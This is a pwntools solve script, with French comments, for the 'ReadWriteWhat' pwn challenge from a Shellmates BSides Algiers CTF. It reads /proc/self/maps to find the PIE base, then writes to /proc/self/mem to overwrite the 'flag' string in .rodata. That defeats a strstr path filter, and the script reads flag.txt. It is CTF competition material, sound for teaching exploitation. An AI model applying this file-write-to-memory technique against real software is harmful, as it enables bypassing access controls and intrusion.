#!/usr/bin/env python3
"""
ReadWriteWhat (pwn, id 76) — Shellmates BSides Algiers 2k26

Le programme est un editeur de fichiers : "View any file, edit any file",
mais open_file() refuse tout chemin contenant la sous-chaine "flag" (strstr).
Le binaire est PIE mais on peut lire /proc/self/maps pour retrouver sa base.
La chaine litterale "flag" utilisee par strstr se trouve dans .rodata a
l'offset 0x2014. On ouvre /proc/self/mem en ecriture et on remplace ces
4 octets par "xxxx" : le filtre ne matche plus, puis on view flag.txt.
"""
from pwn import *
import sys, os, re

context.log_level = 'info'
os.chdir(os.path.dirname(os.path.abspath(__file__)))

HOST = "pwn-readwritewhat.challenges.bsides.shellmates.club"
PORT = 11411

def main():
    local = len(sys.argv) > 1 and sys.argv[1] == "local"
    p = process('./chall') if local else remote(HOST, PORT)

    def menu():
        p.recvuntil(b'> ')

    # 1. Lire /proc/self/maps pour trouver la base PIE du binaire
    menu()
    p.sendline(b'1')
    p.recvuntil(b'Path: ');  p.sendline(b'/proc/self/maps')
    p.recvuntil(b'Offset: '); p.sendline(b'0')
    p.recvuntil(b'Size: ');  p.sendline(b'4096')
    maps = p.recvuntil(b'\n--- end ---')
    m = re.search(rb'^([0-9a-f]+)-[0-9a-f]+ r--p 00000000 .*?/chall\s*$', maps, re.M)
    if not m:
        log.error("Base PIE introuvable dans /proc/self/maps")
        print(maps.decode(errors='replace'))
        sys.exit(1)
    base = int(m.group(1), 16)
    log.success(f"Base PIE: {hex(base)}")

    # 2. Ecrire "xxxx" par-dessus le litteral "flag" dans .rodata (base + 0x2014)
    target = base + 0x2014
    p.recvuntil(b'\n')
    menu()
    p.sendline(b'2')
    p.recvuntil(b'Path: ');  p.sendline(b'/proc/self/mem')
    p.recvuntil(b'Offset: '); p.sendline(str(target).encode())
    p.recvuntil(b'Data (hex): '); p.sendline(b'78787878')  # "xxxx"
    log.info(p.recvuntil(b'\n'))

    # 3. Lire flag.txt : le filtre strstr(path, "flag") ne matche plus
    menu()
    p.sendline(b'1')
    p.recvuntil(b'Path: ');  p.sendline(b'flag.txt')
    p.recvuntil(b'Offset: '); p.sendline(b'0')
    p.recvuntil(b'Size: ');  p.sendline(b'200')
    out = p.recvuntil(b'--- end ---')
    print(out.decode(errors='replace'))
    m = re.search(rb'shellmates\{[^}]+\}', out)
    if m:
        print("FLAG:", m.group().decode())
    p.close()

if __name__ == "__main__":
    main()
